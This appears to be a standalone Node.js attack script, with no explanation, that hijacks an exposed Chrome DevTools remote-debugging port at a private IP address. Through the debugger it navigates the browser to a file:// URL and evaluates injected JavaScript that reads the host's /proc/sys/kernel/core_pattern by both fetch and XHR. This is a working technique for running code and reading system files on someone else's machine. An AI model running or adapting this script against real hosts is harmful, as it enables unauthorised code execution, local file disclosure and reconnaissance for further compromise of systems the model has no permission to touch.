const host='192.168.9.96', port='9222';
const targets=await (await fetch(`http://${host}:${port}/json`)).json();
const page=targets.find(t=>t.type==='page')||targets[0];
const ws=new WebSocket(page.webSocketDebuggerUrl); let id=0; const pending=new Map();
function send(m,p={},to=8000){return new Promise((res,rej)=>{const mid=++id;pending.set(mid,{res,rej});ws.send(JSON.stringify({id:mid,method:m,params:p}));setTimeout(()=>{if(pending.has(mid)){pending.delete(mid);rej(new Error('timeout '+m));}},to);});}
ws.addEventListener('message',ev=>{const m=JSON.parse(typeof ev.data==='string'?ev.data:ev.data.toString());if(m.id&&pending.has(m.id)){const p=pending.get(m.id);pending.delete(m.id);m.error?p.rej(new Error(JSON.stringify(m.error))):p.res(m.result);}});
await new Promise((res,rej)=>{ws.addEventListener('open',res);ws.addEventListener('error',rej);setTimeout(()=>rej(new Error('open timeout')),8000);});
try{
  await send('Page.navigate',{url:'file:///data/chrome/testfile.txt'});
  await new Promise(r=>setTimeout(r,1200));
  const expr=`(async()=>{try{let r=await fetch('file:///proc/sys/kernel/core_pattern');return 'fetch:'+await r.text();}catch(e){return 'fetcherr:'+e}})()`;
  const r=await send('Runtime.evaluate',{expression:expr,returnByValue:true,awaitPromise:true});
  console.log('fetch', JSON.stringify(r.result&&r.result.value));
  const expr2=`(()=>{try{let x=new XMLHttpRequest();x.open('GET','file:///proc/sys/kernel/core_pattern',false);x.send();return 'xhr:'+x.responseText;}catch(e){return 'xhrerr:'+e}})()`;
  const r2=await send('Runtime.evaluate',{expression:expr2,returnByValue:true});
  console.log('xhr', JSON.stringify(r2.result&&r2.result.value));
}catch(e){console.log('ERR',e.message);}
ws.close(); process.exit(0);
